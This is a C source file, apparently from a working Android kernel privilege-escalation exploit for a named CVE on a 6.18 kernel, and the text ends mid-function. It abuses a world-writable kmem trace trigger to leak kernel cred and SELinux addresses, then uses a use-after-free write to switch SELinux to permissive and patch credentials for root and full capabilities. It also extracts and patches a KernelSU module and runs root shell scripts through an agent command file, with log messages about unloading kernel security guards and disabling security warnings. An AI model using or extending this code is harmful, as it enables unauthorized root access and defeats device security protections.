/*
 * ctest - cred discovery probe for CVE-2026-99491 on 6.18.21 (PYB110)
 *
 * Arms kmem:kmem_cache_alloc / kmem:kmalloc through the world-writable
 * kmem/rss_stat trigger, execs a child (prepare_exec_creds allocates the
 * committed cred + SELinux blob), then scans the raw per-CPU trace for the
 * pair: cred_jar req 0xb8 at prepare_creds+51a350c and the blob kmalloc
 * right after it.
 *
 * usage: ctest [-v]
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define TR_PATH "/sys/kernel/tracing"

#include "W61821_uaf_write.inc"
#define TR_PAGE 4096UL

/* PYB110 6.18.21 g7fcbff */
#define CRED_REQ 0xb8ULL
#define CRED_SITE_LOW21 0x15350cUL
#define BLOB_REQ_MIN 16ULL
#define BLOB_REQ_MAX 64ULL
#define BLOB_SITE_A 0x15d9acUL
#define BLOB_SITE_B 0x15d9d0UL

/* ---- Shark engine mode: `run` ---- */
#define WACOM_KO "/data/local/tmp/ksu.ko"
#define WACOM_PKL "/data/local/tmp/pkl"
#define WACOM_KO_ORIG "/data/system/packages.list"

static const char *manager_pkg(void) {
    const char *rt = getenv("PYB110_MANAGER");

    if (!rt || !*rt)
        return "me.weishu.kernelsu";
    if (!strcmp(rt, "finasu"))
        return "me.yuki.fina";
    if (!strcmp(rt, "next"))
        return "com.rifsxd.ksunext";
    if (!strcmp(rt, "bakasu"))
        return "com.resukisu.resukisu";
    if (!strcmp(rt, "sukisu"))
        return "com.sukisu.ultra";
    if (!strcmp(rt, "yukisu"))
        return "org.rouyashiki.yukisu";
    if (!strcmp(rt, "sukisu_nova"))
        return "com.sukisu.nova";
    /* Modified 2026-12-04: preserve the assistant-selected full manager package name. */
    return rt;
}

static int shell_capture(const char *cmd, char *out, size_t cap) {
    FILE *f = popen(cmd, "r");
    size_t used = 0;

    if (!f)
        return -1;
    while (used + 1 < cap) {
        size_t n = fread(out + used, 1, cap - 1 - used, f);

        if (!n)
            break;
        used += n;
    }
    out[used] = 0;
    return pclose(f) == 0 ? 0 : -1;
}

/* Obfuscated manager builds rename libksud.so; identify it by content. */
static int lib_has_ksud_str(const char *path) {
    static const char needle[] = "extract-binary";
    char buf[1 << 16];
    size_t nl = sizeof(needle) - 1, keep = 0;
    int fd = open(path, O_RDONLY);
    ssize_t n;

    if (fd < 0)
        return 0;
    for (;;) {
        n = read(fd, buf + keep, sizeof(buf) - keep);
        if (n <= 0)
            break;
        {
            size_t total = keep + (size_t)n;

            if (memmem(buf, total, needle, nl)) {
                close(fd);
                return 1;
            }
            keep = total < nl - 1 ? total : nl - 1;
            memmove(buf, buf + total - keep, keep);
        }
    }
    close(fd);
    return 0;
}

/* Established marker for obfuscated manager builds: `--version` mentions uapi. */
static int ksud_ver_ok(const char *path) {
    char cmd[640], out[256];

    snprintf(cmd, sizeof(cmd), "timeout 3 '%s' --version 2>&1 | head -n 1", path);
    out[0] = 0;
    (void)shell_capture(cmd, out, sizeof(out));
    return strstr(out, "uapi") != NULL;
}

static int resolve_ksud(char *out, size_t cap) {
    const char *env = getenv("PYB110_KSUD");

    if (env && *env && access(env, X_OK) == 0) {
        snprintf(out, cap, "%s", env);
        return 0;
    }
    {
        char cmd[512], res[1024], *p, *nl, *sfx;
        static const char *libs[] = {
            "/lib/arm64/libksud.so", "/lib/arm64/libksud_lib.so",
            "/lib/arm64/libksud64.so", "/lib/arm64/libksu.so"
        };

        snprintf(cmd, sizeof(cmd), "pm path '%s' 2>/dev/null", manager_pkg());
        if (shell_capture(cmd, res, sizeof(res)) != 0)
            return -1;
        p = strstr(res, "package:");
        if (!p)
            return -1;
        p += 8;
        nl = strchr(p, '\n');
        if (nl)
            *nl = 0;
        sfx = strstr(p, "/base.apk");
        if (!sfx)
            return -1;
        {
            char apk[640], dir[640];
            size_t dl = (size_t)(sfx - p);

            if (dl >= sizeof(dir))
                dl = sizeof(dir) - 1;
            memcpy(dir, p, dl);
            dir[dl] = 0;
            snprintf(apk, sizeof(apk), "%s", p);
            for (unsigned i = 0; i < sizeof(libs) / sizeof(libs[0]); i++) {
                struct stat st;

                snprintf(out, cap, "%s%s", dir, libs[i]);
                if (access(out, X_OK) != 0)
                    continue;
                if (stat(out, &st) == 0 && st.st_size >= 2000000 &&
                    ksud_ver_ok(out))
                    return 0;
            }
            {
                int pass;

                for (pass = 0; pass < 2; pass++) {
                    char ls[768], c2[700], *save = NULL, *t;

                    snprintf(c2, sizeof(c2), "ls '%s/lib/arm64' 2>/dev/null", dir);
                    ls[0] = 0;
                    (void)shell_capture(c2, ls, sizeof(ls));
                    for (t = strtok_r(ls, " \t\n", &save); t;
                         t = strtok_r(NULL, " \t\n", &save)) {
                        struct stat st;
                        char cand[800];

                        if (strncmp(t, "lib", 3) || !strstr(t, ".so"))
                            continue;
                        snprintf(cand, sizeof(cand), "%s/lib/arm64/%s", dir, t);
                        if (access(cand, X_OK) != 0)
                            continue;
                        if (stat(cand, &st) != 0 || st.st_size < 2000000)
                            continue;
                        if ((pass == 0 ? ksud_ver_ok(cand)
                                       : lib_has_ksud_str(cand))) {
                            snprintf(out, cap, "%s", cand);
                            UHIDROOT_LOG("[f] ksud probed: %s\n", t);
                            return 0;
                        }
                    }
                }
            }
            /* libs may sit compressed inside the APK; stage ksud in tmp */
            {
                static const char *zents[] = {
                    "lib/arm64-v8a/libksud.so", "lib/arm64/libksud.so"
                };

                for (unsigned i = 0; i < 2; i++) {
                    struct stat st;
                    char c2[900], sink[128];

                    unlink("/data/local/tmp/.ksud_tmp");
                    snprintf(c2, sizeof(c2),
                             "unzip -p '%s' '%s' > /data/local/tmp/.ksud_tmp 2>/dev/null; "
                             "chmod 755 /data/local/tmp/.ksud_tmp 2>/dev/null",
                             apk, zents[i]);
                    (void)shell_capture(c2, sink, sizeof(sink));
                    if (stat("/data/local/tmp/.ksud_tmp", &st) == 0 &&
                        st.st_size > 100000) {
                        snprintf(out, cap, "%s", "/data/local/tmp/.ksud_tmp");
                        UHIDROOT_LOG("[f] ksud staged from apk (%s)\n", zents[i]);
                        return 0;
                    }
                }
            }
        }
    }
    return -1;
}

/* The driver cannot read the real packages.list (track_throne gets
 * EACCES), so the KO reads a mirror instead.  The mirror must list every
 * installed package: track_throne prunes allowlist entries that are not
 * in it, and only the manager entry is needed for crowning.  0 = patched,
 * 1 = nothing to patch, -1 = missing. */
static int patch_ko_path(void) {
    int fd = open(WACOM_KO, O_RDWR);
    struct stat st;
    unsigned char *buf;
    ssize_t n;
    size_t nl;
    int patched = 0;

    if (fd < 0)
        return -1;
    if (fstat(fd, &st) != 0 || st.st_size <= 0) {
        close(fd);
        return -1;
    }
    buf = malloc((size_t)st.st_size);
    if (!buf) {
        close(fd);
        return -1;
    }
    n = pread(fd, buf, (size_t)st.st_size, 0);
    if (n != st.st_size) {
        free(buf);
        close(fd);
        return -1;
    }
    nl = strlen(WACOM_KO_ORIG) + 1;
    for (ssize_t i = 0; i + (ssize_t)nl <= n; i++) {
        if (!memcmp(buf + i, WACOM_KO_ORIG, nl)) {
            size_t rl = strlen(WACOM_PKL) + 1;

            memset(buf + i, 0, nl);
            if (rl <= nl)
                memcpy(buf + i, WACOM_PKL, rl - 1);
            else
                memcpy(buf + i, WACOM_PKL, nl - 1);
            patched = 1;
        }
    }
    if (patched) {
        if (pwrite(fd, buf, (size_t)n, 0) != n)
            patched = -1;
        fsync(fd);
    }
    free(buf);
    close(fd);
    return patched > 0 ? 0 : (patched == 0 ? 1 : -1);
}

/* Direct runs often start right after boot; am/pm need system_server. */
static void wait_boot_completed(void) {
    for (int i = 0; i < 240; i++) {
        char v[64] = { 0 };

        if (shell_capture("getprop sys.boot_completed 2>/dev/null", v, sizeof(v)) == 0 &&
            v[0] == '1')
            return;
        usleep(500000);
    }
}

static int ensure_assets(void) {
    char ksud[512], cmd[1024], sink[64];
    const char *kmi = getenv("PYB110_KMI");

    if (!kmi || !*kmi)
        kmi = "android17-6.18";
    /* Mirror the real package list for track_throne: it crowns the
       manager from this file and prunes the allowlist against it.  Keep
       only package records: pm may print errors (e.g. inaccessible
       secondary users) on stdout and those lines break the parser.  Keep
       the tail fields, and drop the ",<other-user-uid>" suffix that
       `pm list packages -U` prints for multi-user packages. */
    if (shell_capture("pm list packages -U 2>/dev/null | grep '^package:' | "
                      "sed 's/^package://; s/ uid:/ /; s/,.*//; s/$/ 0 0 0 0 0/' > " WACOM_PKL,
                      sink, sizeof(sink)) != 0) { /* ignore rc */ }
    if (resolve_ksud(ksud, sizeof(ksud)) != 0) {
        UHIDROOT_LOG("[-] ksud not found\n");
        return -1;
    }
    unlink(WACOM_KO);
    snprintf(cmd, sizeof(cmd),
             "'%s' debug extract-binary %s_kernelsu.ko %s >/dev/null 2>&1",
             ksud, kmi, WACOM_KO);
    if (shell_capture(cmd, sink, sizeof(sink)) != 0) { /* ignore rc */ }
    if (patch_ko_path() < 0) {
        UHIDROOT_LOG("[-] KO extract failed\n");
        return -1;
    }
    return 0;
}

static int verbose;
/* Shark engine: single ELF.  The gated child runs agent_main() in-process. */
static int engine_run;
/* Let ksud late-load relocate and insert the KO itself (test path). */
static int late_only;
extern int agent_main(void);

static __attribute__((unused)) long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}

static int trace_wr(const char *path, const char *s) {
    int fd = open(path, O_WRONLY);
    if (fd < 0)
        return -1;
    ssize_t n = write(fd, s, strlen(s));
    close(fd);
    return n < 0 ? -1 : 0;
}

static __attribute__((unused)) int read_int_file(const char *path) {
    char b[32];
    int fd = open(path, O_RDONLY);
    ssize_t n;
    if (fd < 0)
        return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return atoi(b);
}

static void trace_drain_cpu(int cpu) {
    static unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    {
        size_t total = 0;
        while (total < (16UL << 20)) {
            ssize_t n = read(fd, tmp, sizeof(tmp));
            if (n <= 0)
                break;
            total += (size_t)n;
        }
    }
    close(fd);
}

static void trace_reset(void) {
    int fd = open(TR_PATH "/trace", O_WRONLY | O_TRUNC);
    if (fd >= 0)
        close(fd);
    for (int c = 0; c < 8; c++)
        trace_drain_cpu(c);
}

static void trace_kick(void) {
    size_t n = 4UL << 20;
    unsigned char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += TR_PAGE)
        p[i] = 1;
    munmap(p, n);
}

static int text_has_kmem(void) {
    static char b[1 << 20];
    int fd = open(TR_PATH "/trace", O_RDONLY);
    ssize_t n;
    char *hit;

    if (fd < 0)
        return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    b[n] = 0;
    hit = strstr(b, "kmem_cache_alloc:");
    return hit != NULL;
}

static void warm_exec(void) {
    pid_t p = fork();

    if (p == 0) {
        execl("/system/bin/true", "true", (char *)NULL);
        _exit(127);
    }
    if (p > 0)
        waitpid(p, NULL, 0);
}

static int orig_bufkb;

static int trace_prepare(void) {
    char path[128];

    snprintf(path, sizeof(path), TR_PATH "/events/kmem/rss_stat/trigger");
    orig_bufkb = read_int_file(TR_PATH "/buffer_size_kb");
    trace_wr(TR_PATH "/buffer_size_kb", "16384");
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    trace_wr(path, "!enable_event:kmem:kmem_cache_alloc\n");
    trace_wr(path, "!enable_event:kmem:kmalloc\n");
    trace_wr(path, "!disable_event:kmem:kmem_cache_alloc\n");
    trace_wr(path, "!disable_event:kmem:kmalloc\n");

    trace_wr(path, "enable_event:kmem:kmem_cache_alloc\n");
    trace_wr(path, "enable_event:kmem:kmalloc\n");
    for (int tries = 0; tries < 4; tries++) {
        int hit;

        trace_wr(TR_PATH "/events/kmem/rss_stat/enable", "1");
        trace_wr(TR_PATH "/tracing_on", "1");
        trace_kick();
        warm_exec();
        usleep(60000);
        hit = text_has_kmem();
        if (verbose)
            UHIDROOT_LOG("[t] arm try %d text_hit=%d\n", tries, hit);
        trace_wr(TR_PATH "/tracing_on", "0");
        trace_reset();
        if (hit) {
            trace_wr(TR_PATH "/tracing_on", "1");
            return 0;
        }
    }
    return -1;
}

static unsigned u32le(const unsigned char *b) {
    unsigned v;
    memcpy(&v, b, 4);
    return v;
}

static unsigned long long u64le(const unsigned char *b) {
    unsigned long long v;
    memcpy(&v, b, 8);
    return v;
}

struct scan_res {
    int pid_hits, cred_hits, blob_hits, dup, total_data;
    int cred_any, cache_any;
    unsigned long long avc[4];
    int navc;
    unsigned long long creds[8];
    unsigned long long pair_cred[8], pair_blob[8];
    int npairs, ncreds;
    struct { unsigned type; int n; } hist[16];
    int nhist;
};

/*
 * ring entry (type word at o, entry at p=o+4):
 *   p+0  common_type(u16) flags preempt pid(u32)@p+4
 *   p+8  call_site          p+16 ptr
 *   p+24 __string desc = (len<<16)|offset(entry-relative)
 *   p+28 pad                p+32 bytes_req  p+40 bytes_alloc
 *   p+48 gfp_flags(u64)     p+56 node(i32)  p+60 accounted(u8)
 *   p+61 name string for kmem_cache_alloc
 * kmalloc has no name/pad: req@p+24 alloc@p+32 gfp@p+40 node@p+48.
 */
static void scan_ring(const unsigned char *b, size_t n, int pid,
                      struct scan_res *r) {
    unsigned long long pending = 0;

    memset(r, 0, sizeof(*r));
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = u64le(b + base + 8);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = u32le(b + o), tl = hdr & 31;
            size_t total, elen;
            const unsigned char *p;
            unsigned etype, epid;

            if (tl == 29) {
                if (!(hdr >> 5))
                    break;
                total = 4 + u32le(b + o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + u32le(b + o + 4);
            } else {
                total = 4 + tl * 4;
            }
            if (total < 8 || o + total > end)
                break;
            p = b + o + (tl == 0 ? 8 : 4);
            elen = total - (size_t)(p - (b + o));
            etype = (unsigned)u32le(p) & 0xffff;
            epid = (int)u32le(p + 4);

            if (etype == 0x13a && elen >= 61 &&
                (unsigned long long)(u64le(p + 8) & 0x1fffffUL) == CRED_SITE_LOW21 &&
                u32le(p + 4) != (unsigned)pid) {
                unsigned d2 = u32le(p + 24);
                UHIDROOT_LOG("[Y] pid=%u req=%#llx name=%.*s\n", epid,
                       (unsigned long long)u64le(p + 32),
                       (int)(d2 >> 16), (const char *)(p + (d2 & 0xffff)));
            }
            if (etype == 0x13a && elen >= 61) {
                unsigned l2 = (unsigned)(u64le(p + 8) & 0x1fffffUL);

                r->cache_any++;
                if (l2 == CRED_SITE_LOW21 && u64le(p + 32) == CRED_REQ)
                    r->cred_any++;
            }
            if ((int)epid == pid) {
                r->pid_hits++;
                if (elen >= 52) {
                    int known = 0;

                    for (int k = 0; k < r->nhist; k++)
                        if (r->hist[k].type == etype) {
                            r->hist[k].n++;
                            known = 1;
                        }
                    if (!known && r->nhist < 16) {
                        r->hist[r->nhist].type = etype;
                        r->hist[r->nhist].n = 1;
                        r->nhist++;
                    }
                }
                if (etype == 0x13a && elen >= 61) {
                    unsigned desc = u32le(p + 24);
                    size_t noff = desc & 0xffff;
                    size_t nlen = desc >> 16;
                    unsigned long long site = u64le(p + 8);
                    unsigned long long ptr = u64le(p + 16);
                    unsigned long long req = u64le(p + 32);
                    unsigned low = (unsigned)(site & 0x1fffffUL);

                    if (noff + nlen <= elen && nlen == 9 &&
                        !memcmp(p + noff, "avc_node", 8) && r->navc < 4) {
                        r->avc[r->navc++] = ptr;
                        UHIDROOT_LOG("[a] avc_node pid=%d ptr=%#llx req=%#llx\n",
                               epid, (unsigned long long)ptr,
                               (unsigned long long)req);
                    }
                    if (verbose && r->dup < 10) {
                        r->dup++;
                        UHIDROOT_LOG("[c] site=%#llx ptr=%#llx req=%#llx name=%.*s\n",
                               (unsigned long long)site,
                               (unsigned long long)ptr,
                               (unsigned long long)req,
                               (int)((noff + nlen <= elen) ? nlen : 0),
                               (const char *)(p + noff));
                    }
                    if (low == CRED_SITE_LOW21 && req >= 0x80 && req <= 0x100) {
                        int dup = 0;

                        r->cred_hits++;
                        for (int k = 0; k < r->ncreds; k++)
                            if (r->creds[k] == ptr)
                                dup = 1;
                        if (!dup && r->ncreds < 8)
                            r->creds[r->ncreds++] = ptr;
                        pending = ptr;
                    } else if (pending && low == CRED_SITE_LOW21 &&
                               req >= BLOB_REQ_MIN && req <= BLOB_REQ_MAX) {
                        r->blob_hits++;
                        if (r->npairs < 8) {
                            r->pair_cred[r->npairs] = pending;
                            r->pair_blob[r->npairs] = ptr;
                            r->npairs++;
                        }
                        pending = 0;
                    }
                } else if (etype != 0x13a && elen >= 48 && pending) {
                    unsigned long long site = u64le(p + 8);
                    unsigned long long ptr = u64le(p + 16);
                    unsigned long long req = u64le(p + 24);
                    unsigned low = (unsigned)(site & 0x1fffffUL);

                    if (verbose && r->dup < 10) {
                        r->dup++;
                        UHIDROOT_LOG("[k] type=%#x site=%#llx ptr=%#llx req=%#llx\n",
                               etype, (unsigned long long)site,
                               (unsigned long long)ptr,
                               (unsigned long long)req);
                    }
                    if (req >= BLOB_REQ_MIN && req <= BLOB_REQ_MAX &&
                        (low == BLOB_SITE_A || low == BLOB_SITE_B)) {
                        if (verbose)
                            UHIDROOT_LOG("[k] blob site=%#llx ptr=%#llx req=%#llx type=%#x\n",
                                   (unsigned long long)site,
                                   (unsigned long long)ptr,
                                   (unsigned long long)req, etype);
                        r->blob_hits++;
                        if (r->npairs < 8) {
                            r->pair_cred[r->npairs] = pending;
                            r->pair_blob[r->npairs] = ptr;
                            r->npairs++;
                        }
                        pending = 0;
                    }
                }
            }
            o += total;
        }
    }
}

static const char *exec_path = "/system/bin/true";
static int patch_mode, all_mode, exec_test, fast_mode;
#define LINK_SELINUX_STATE 0xffffffc082999630ULL
#define LINK_ADD_WORKER 0xffffffc080f801bcULL
static int watch_pid;
static pid_t g_assets_pid = -1;
static const char *watch_cmd;
static const char *watch_file = "/data/local/tmp/agent.cmd";

static pid_t spawn_gated_child(int rfd) {
    pid_t p = fork();

    if (p == 0) {
        char c;

        setsid();
        if (read(rfd, &c, 1) != 1)
            _exit(126);
        {
            int dn = open("/dev/null", O_RDWR);

            if (dn >= 0) {
                dup2(dn, 0);
                dup2(dn, 1);
                dup2(dn, 2);
                if (dn > 2)
                    close(dn);
            }
        }
        if (engine_run) {
            execl("/proc/self/exe", "k61821w", "__agent", (char *)NULL);
            _exit(127);
        }
        execl(exec_path, exec_path, (char *)NULL);
        _exit(127);
    }
    return p;
}

#define NCPU 8
struct cpubuf {
    unsigned char *p;
    size_t used;
};

static int drain_cpu(int c, struct cpubuf *cb, size_t cap) {
    char path[128];
    int fd, got = 0;

    snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", c);
    fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return 0;
    for (;;) {
        ssize_t n;

        if (cb->used + 65536 >= cap)
            break;
        n = read(fd, cb->p + cb->used, 65536);
        if (n <= 0)
            break;
        cb->used += (size_t)n;
        got = 1;
    }
    close(fd);
    return got;
}

static void trace_cleanup(void) {
    const char *path = TR_PATH "/events/kmem/rss_stat/trigger";
    char b[32];

    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    trace_wr(path, "disable_event:kmem:kmem_cache_alloc\n");
    trace_wr(path, "disable_event:kmem:kmalloc\n");
    trace_wr(TR_PATH "/events/kmem/rss_stat/enable", "1");
    trace_wr(TR_PATH "/tracing_on", "1");
    trace_kick();
    warm_exec();
    usleep(60000);
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_wr(TR_PATH "/events/kmem/rss_stat/enable", "0");
    trace_wr(path, "!disable_event:kmem:kmem_cache_alloc\n");
    trace_wr(path, "!disable_event:kmem:kmalloc\n");
    trace_wr(path, "!enable_event:kmem:kmem_cache_alloc\n");
    trace_wr(path, "!enable_event:kmem:kmalloc\n");
    if (orig_bufkb > 0) {
        snprintf(b, sizeof(b), "%d", orig_bufkb);
        trace_wr(TR_PATH "/buffer_size_kb", b);
    }
}

static int keep_armed;



static void patch_agent(int pid, unsigned long long cred, int want_root,
                        int want_caps);

static void run_tool(const char *a, const char *b, const char *c);
static void patch_full_caps(int pid, unsigned long long cred);
static int file_contains(const char *path, const char *needle);
static int modules_live(const char *name);

static int run_capture(char *const argv[], char *out, size_t cap) {
    int pfd[2];
    pid_t p;
    size_t used = 0;
    int st;

    out[0] = 0;
    if (pipe(pfd) != 0)
        return -1;
    p = fork();
    if (p == 0) {
        dup2(pfd[1], 1);
        dup2(pfd[1], 2);
        close(pfd[0]);
        close(pfd[1]);
        execv(argv[0], argv);
        _exit(127);
    }
    close(pfd[1]);
    if (p < 0) {
        close(pfd[0]);
        return -1;
    }
    for (;;) {
        ssize_t n = read(pfd[0], out + used, cap - 1 - used);

        if (n <= 0)
            break;
        used += (size_t)n;
        if (used + 1 >= cap)
            break;
    }
    close(pfd[0]);
    out[used] = 0;
    waitpid(p, &st, 0);
    return 0;
}

static void repair_screenshot(void) {
    char out[2048], ksud[512], script[1024];
    int tries;

    unlink("/data/local/tmp/.shotok");
    for (tries = 0; tries < 20; tries++) {
        char *argv[] = { (char *)"/system/bin/pm", (char *)"path",
                         (char *)manager_pkg(), NULL };

        if (run_capture(argv, out, sizeof(out)) == 0 &&
            strstr(out, "package:"))
            break;
        usleep(500000);
    }
    if (tries >= 20) {
        UHIDROOT_LOG("[a] screenshot repair: package service unavailable\n");
        return;
    }
    {
        char *p = strstr(out, "package:") + 8;
        char *nl = strchr(p, '\n');

        if (nl)
            *nl = 0;
        snprintf(ksud, sizeof(ksud), "%s", p);
    }
    {
        char *sfx = strstr(ksud, "/base.apk");

        if (sfx)
            snprintf(sfx, sizeof(ksud) - (size_t)(sfx - ksud),
                     "/lib/arm64/libksud.so");
        else {
            UHIDROOT_LOG("[a] screenshot repair: unexpected apk path\n");
            return;
        }
    }
    snprintf(script, sizeof(script),
             "printf 'pm enable com.oplus.exsystemservice\\n"
             "am start-service -n com.oplus.exsystemservice/"
             ".OplusIsolatedSystemService\\nexit\\n' | '%s' debug su "
             ">/dev/null 2>&1", ksud);
    run_tool("/system/bin/sh", "-c", script);
    for (tries = 0; tries < 40; tries++) {
        char *argv[] = { (char *)"/system/bin/service", (char *)"list", NULL };

        run_capture(argv, out, sizeof(out));
        if (strstr(out, "color_screenshot")) {
            int mf = open("/data/local/tmp/.shotok", O_WRONLY | O_CREAT | O_TRUNC, 0666);

            if (mf >= 0) {
                if (write(mf, "1", 1) < 0) { /* ignore */ }
                close(mf);
            }
            break;
        }
        usleep(500000);
    }
    UHIDROOT_LOG("[a] screenshot_service=%d\n",
           file_contains("/data/local/tmp/.shotok", "1"));
}

static void run_tool(const char *a, const char *b, const char *c) {
    pid_t p = fork();
    int st;

    if (p == 0) {
        char *argv[4] = { (char *)a, (char *)b, (char *)c, NULL };

        execv(a, argv);
        _exit(127);
    }
    if (p > 0)
        waitpid(p, &st, 0);
}

static int file_first_char(const char *path, char *out) {
    int fd = open(path, O_RDONLY);
    ssize_t n;

    if (fd < 0)
        return -1;
    n = read(fd, out, 1);
    close(fd);
    return n == 1 ? 0 : -1;
}

static int modules_live(const char *name) {
    char b[8192];
    int fd = open("/proc/modules", O_RDONLY);
    ssize_t n;
    char *line, *save = NULL;

    if (fd < 0)
        return 0;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    b[n] = 0;
    for (line = strtok_r(b, "\n", &save); line;
         line = strtok_r(NULL, "\n", &save))
        if (!strncmp(line, name, strlen(name)) && strstr(line, " Live "))
            return 1;
    return 0;
}

static int modules_have(const char *name) {
    char b[8192];
    int fd = open("/proc/modules", O_RDONLY);
    ssize_t n;

    if (fd < 0)
        return 0;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    b[n] = 0;
    return strstr(b, name) != NULL;
}

static int try_permissive(unsigned long long st) {
    char v = 0;

    for (int t = 0; t < 8; t++) {
        uaf_write_once(st, 1024, 1);
        if (!file_first_char("/sys/fs/selinux/enforce", &v) && v == '0')
            return 0;
    }
    return -1;
}

static int file_contains(const char *path, const char *needle) {
    char b[8192];
    int fd = open(path, O_RDONLY);
    ssize_t n;

    if (fd < 0)
        return 0;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    b[n] = 0;
    return strstr(b, needle) != NULL;
}

static int try_initialized(unsigned long long st) {
    char v = 0;

    for (int t = 0; t < 8; t++) {
        uaf_write_once(st + 1, 1024, 0);
        if (!file_first_char("/sys/fs/selinux/mls", &v) && v == '1')
            return 0;
    }
    return -1;
}

static char g_ksud_path[512];

static int resolve_manager_ksud(void) {
    return resolve_ksud(g_ksud_path, sizeof(g_ksud_path));
}

static int manager_pid(void) {
    char out[256];

    if (run_capture((char *[]){ (char *)"/system/bin/pidof",
                                (char *)manager_pkg(), NULL },
                    out, sizeof(out)) != 0)
        return -1;
    return atoi(out);
}

/* ksud's late-load restart hardcodes KernelSU's activity class, which does
 * not exist in the rebranded managers; resolve the real launcher instead. */
static int launch_manager(void) {
    char cmd[640], out[640], *nl;

    snprintf(cmd, sizeof(cmd),
             "cmd package resolve-activity --brief '%s' 2>/dev/null | grep '/' | tail -n 1",
             manager_pkg());
    out[0] = 0;
    if (shell_capture(cmd, out, sizeof(out)) != 0)
        return -1;
    nl = strchr(out, '\n');
    if (nl)
        *nl = 0;
    if (!strchr(out, '/'))
        return -1;
    snprintf(cmd, sizeof(cmd), "am start -n '%s' >/dev/null 2>&1", out);
    return shell_capture(cmd, out, sizeof(out));
}

/* Yuehong workbench safety settings (PYB110_YH_*, injected by the runner).
 * The plant runs as shell; the root commands are executed by the uid-0 agent
 * through its "run" executor, in the permissive pre-loadksu window. Every mode
 * runs the SAME canonical script (PYB110_YH_SAFETY, staged by the runner):
 * safe mode marks per-module /data/adb/modules/<id>/disable (never the global
 * /data/adb/ksu/disable), off is a no-op; guard/riskdetect are verified by the
 * script itself. The agent does not inherit the plant's environment, so the
 * wrapper embeds the script path and exports YH_SAFETY_RES explicitly.
 * Best-effort: never changes the exploit verdict. */
static void yh_pre_ksu_safety(void) {
    const char *sf = getenv("PYB110_YH_SAFE_FLAG");
    const char *rg = getenv("PYB110_YH_RMMOD_GUARD");
    const char *sr = getenv("PYB110_YH_STOP_RISKDETECT");
    const char *yp = getenv("PYB110_YH_SAFETY");
    char script[2048];
    int fd;

    if (!sf && !rg && !sr)
        return;
    if (!yp || !yp[0]) {
        printf("[设置] 安全设置脚本缺失（跳过，不影响提权结果）\n");
        fflush(stdout);
        return;
    }
    snprintf(script, sizeof(script),
             "#!/system/bin/sh\n"
             "export YH_SAFETY_RES=/data/local/tmp/yh_safety.res\n"
             "if [ -f '%s' ]; then\n"
             "  exec sh '%s' %s %s %s\n"
             "else\n"
             "  echo '[设置] 安全设置脚本缺失（跳过，不影响提权结果）'\n"
             "  echo flag:1 >> \"$YH_SAFETY_RES\"\n"
             "  echo guard:1 >> \"$YH_SAFETY_RES\"\n"
             "  echo risk:1 >> \"$YH_SAFETY_RES\"\n"
             "  echo done >> \"$YH_SAFETY_RES\"\n"
             "fi\n",
             yp, yp,
             (sf && sf[0] == '1') ? "1" : "0",
             (sr && sr[0] == '1') ? "1" : "0",
             (rg && rg[0] == '1') ? "1" : "0");

    unlink("/data/local/tmp/yh_safety.res");
    fd = open("/data/local/tmp/yh_safety.res", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (fd >= 0)
        close(fd);
    fd = open("/data/local/tmp/yh_safety.sh", O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd < 0)
        return;
    if (write(fd, script, strlen(script)) < 0) {
        close(fd);
        return;
    }
    close(fd);
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        const char *c = "run /system/bin/sh /data/local/tmp/yh_safety.sh\n";

        if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
        close(fd);
    }
    for (int i = 0; i < 60; i++) {
        if (file_contains("/data/local/tmp/yh_safety.res", "done"))
            break;
        usleep(100000);
    }
    {
        char rb[512];
        int rfd = open("/data/local/tmp/yh_safety.res", O_RDONLY);
        ssize_t rn = rfd >= 0 ? read(rfd, rb, sizeof(rb) - 1) : -1;

        if (rfd >= 0)
            close(rfd);
        if (rn > 0) {
            rb[rn] = 0;
            if (sf && sf[0] == '1') {
                int ok = strstr(rb, "flag:0") != NULL;
                printf("[设置] 安全模式%s（native root，KernelSU 激活前）\n",
                       ok ? "：模块禁用旗标已写入（重启后生效）" : "旗标写入失败（不影响提权结果）");
            }
            if (rg && rg[0] == '1')
                printf("[设置] 卸载内核安全防护 %s（native root，KernelSU 激活前）\n",
                       strstr(rb, "guard:0") ? "完成" : "失败（不影响提权结果）");
            if (sr && sr[0] == '1')
                printf("[设置] 停用安全警告 %s（native root，KernelSU 激活前）\n",
